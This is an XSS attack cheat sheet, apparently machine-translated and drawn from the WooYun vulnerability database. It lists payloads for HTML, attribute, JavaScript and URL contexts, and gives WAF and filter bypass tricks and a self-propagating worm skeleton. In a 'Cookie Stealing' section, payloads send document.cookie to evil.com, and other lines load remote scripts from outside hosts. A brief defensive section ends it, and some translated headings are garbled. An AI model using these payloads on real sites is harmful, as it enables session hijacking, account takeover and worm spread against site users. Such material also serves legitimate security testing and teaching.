# Web Security – XSS (Cross-Site Scripting)

> Source: WooYun Vulnerability Database (7,532 XSS cases) | Extracted from web-injection.md

## II. XSS: Cross-Site Scripting

### 2.1 The Nature of the Vulnerability

```
User input(data) -> Uncoded output → Browser parses it as code → Script execution
```

**Core formula**: XSS = breach of the trust boundary + output-context obfuscation (semantic changes in data within HTML/JS/CSS/URLs)

### 2.2 Detection Methods

#### High-risk output points

| Output point | Trigger condition | Typical scenario |
|-------|---------|---------|
| User nickname/signature | Page loading | Personal profile page, comments, friends list |
| Search box autocomplete | Search operation | Search results page |
| Comments/Messages | Content Display | Forums, Blogs, Product Reviews |
| File Name/Description | File List | Cloud Drive, Photo Album |
| Email body/title | Open email | Email system |
| Order Notes | View in the backend | E-commerce backend, work order system |

**Hidden output points**(prone to being overlooked): HTTP headers (XFF/UA entries in logs), WAP submissions displayed on PCs, client nicknames rendered in the web interface, draft boxes/review lists.

#### Quick Context Assessment

```
Output at<script> Inside? -> JS context (check the quote type)
Is the output within the attribute value?-> Attribute context (check the attribute type)
Is the output within the tag content?-> HTMLContext (check for special tags)textarea/title)
Output atURLIn China?-> URLContext (check protocol restrictions)
Output atCSSIn China?-> CSSContext (check)expressionsupport)
```

### 2.3 Context Payload

#### HTML Tag Content

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe src="javascript:alert(1)">
```

####HTML attribute value

```html
" onclick=alert(1) "
" onfocus=alert(1) autofocus="
"><script>alert(1)</script><"
" onmouseover=alert(1) x="
```

#### JavaScript Strings

```javascript
';alert(1);//
'-alert(1)-'
\';alert(1);//
</script><script>alert(1)</script>
```

#### URL Context

```
javascript:alert(1)
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
```

### 2.4 WAF/Filter Bypass Techniques

#### Encoding Bypassing

```html
<!-- HTMLentity-->
&#60;script&#62;alert(1)&#60;/script&#62;
&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;
<!-- Base64 + dataprotocol-->
<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
<!-- CSScode(IE) -->
xss:\65\78\70\72\65\73\73\69\6f\6e(alert(1))
```

#### Tag/Attribute Transformation

```html
<ScRiPt>alert(1)</sCrIpT>              <!-- Case sensitivity confusion-->
<script/src=//xss.com/x.js>            <!-- Replace spaces with slashes-->
<img src=x onerror=alert(1)>           <!-- No quotation marks-->
<scrscriptipt>alert(1)</scrscriptipt>  <!-- Double-writing to bypass-->
<scr\x00ipt>alert(1)</script>          <!-- Bypassing with null characters-->
```

#### Alternative Event Processor

```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<input onfocus=alert(1) autofocus>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
<audio src=x onerror=alert(1)>
<details open ontoggle=alert(1)>
<body onload=alert(1)>
```

#### Specific WAF Bypasses

```html
.<script src=http://localhost/1.js>.    <!-- Security Treasure: Add dots before and after-->
<!--[if true]><img onerror=alert(1) src=--> <!-- Annotation interference-->
```

#### Bypassing length restrictions

```html
<script src=//xss.pw/j>                <!-- Shortest external loading-->
<!-- DOMmontage-->
<script>var s=document.createElement('script');s.src='//x.com/x.js';document.body.appendChild(s)</script>
<!-- Bypassing keyword detection via string concatenation-->
<script>window['al'+'ert'](1)</script>
<!-- fromCharCode -->
<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>
```

#### Bypassing HTTPOnly Restrictions

- Use the Flash interface to retrieve user information in place of cookies.
- Switch to CSRF mode: directly perform sensitive operations (change password, add an administrator, read the token).

### 2.5 Utilization Chain

#### Cookie Stealing

```html
<script>new Image().src="https://evil.com/c?="+document.cookie</script>
<img src=x onerror="new Image().src='https://evil.com/c?='+document.cookie">
<script>fetch('https://evil.com/c?='+document.cookie)</script>
```

#### Key DOM XSS Sources and Sinks

**Hazard sources**: `location.hash`, `location.search`, `document.referrer`, `window.name`, `document.URL`

**HazardExchange**: `innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout`, `element.src/href`

#### Core Logic of the XSS Worm

```javascript
// 1. Obtain the current user identity (cookie/token)
// 2. Construct content that includes its own payload.
// 3. Automatic publication/sharing (AJAX POST)
// 4. Trigger condition: Viewing/accessing leads to dissemination.
function worm(){
    jQuery.post("/api/post", {"content": "<Self-propagating payload>"})
}
worm()
```

#### Combined Utilization Model

```
XSS + CSRF -> Obtain a token to perform management operations
XSS + SQLi -> Blind extraction of cookies-> backend injection
XSS -> Account hijacking → privilege escalation → worm propagation
XSStouch system(Leave a message/work order/feedback) -> Obtain the backend administrator's cookie
```

### 2.6 Defensive Measures

-**Output Encoding**(Core): In the HTML context, HTML entities are used; in the JS context, JS encoding is used; in the URL context, URL encoding is used.
- CSP policy restricts script sources
- HTTP-only protected cookies
- Whitelist input validation (to avoid relying on blacklists, as those are always prone to omissions)
-**Common mistakes**: filtering only `<script>` tags; filtering only lowercase characters; front-end filtering can be bypassed using packet capture and interception; single-instance filtering can be bypassed using double-writing attacks.

---

